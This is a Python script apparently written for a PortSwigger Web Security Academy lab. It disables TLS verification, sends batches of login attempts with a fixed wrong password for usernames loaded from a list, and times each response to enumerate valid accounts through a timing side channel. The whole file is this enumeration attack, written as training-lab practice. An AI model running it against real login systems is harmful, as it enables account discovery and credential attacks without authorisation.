import urllib.request, ssl, re, http.cookiejar, urllib.parse, time, json, sys
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
url = 'https://0a6f0052049513ca81605cba006900e4.web-security-academy.net/'
lists = json.load(open(r'C:/Users/akunp/.cursor/projects/empty-window/trenches-playbook-bot/data/authtest_lists.json'))
users = lists['users']
start = int(sys.argv[1]) if len(sys.argv) > 1 else 0
batch = int(sys.argv[2]) if len(sys.argv) > 2 else 60
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
def login_post_raw(user, pwd):
    data = urllib.parse.urlencode({'username': user, 'password': pwd}).encode()
    t0 = time.time()
    try:
        r = op.open(url + 'login', data=data, timeout=30)
        return r.read().decode(), 200, time.time()-t0
    except urllib.error.HTTPError as e:
        return e.read().decode(), e.code, time.time()-t0
results = []
for u in users[start:start+batch]:
    try:
        _, code, t = login_post_raw(u, 'wrongpassword999')
        results.append((u, round(t,2)))
    except Exception as e:
        results.append((u, -1))
json.dump(results, open(r'C:/Users/akunp/.cursor/projects/empty-window/trenches-playbook-bot/data/authtest_times_' + str(start) + '.json', 'w'))
print("done", start, "->", start+batch)
print("slowest:", sorted(results, key=lambda x: -x[1])[:3])
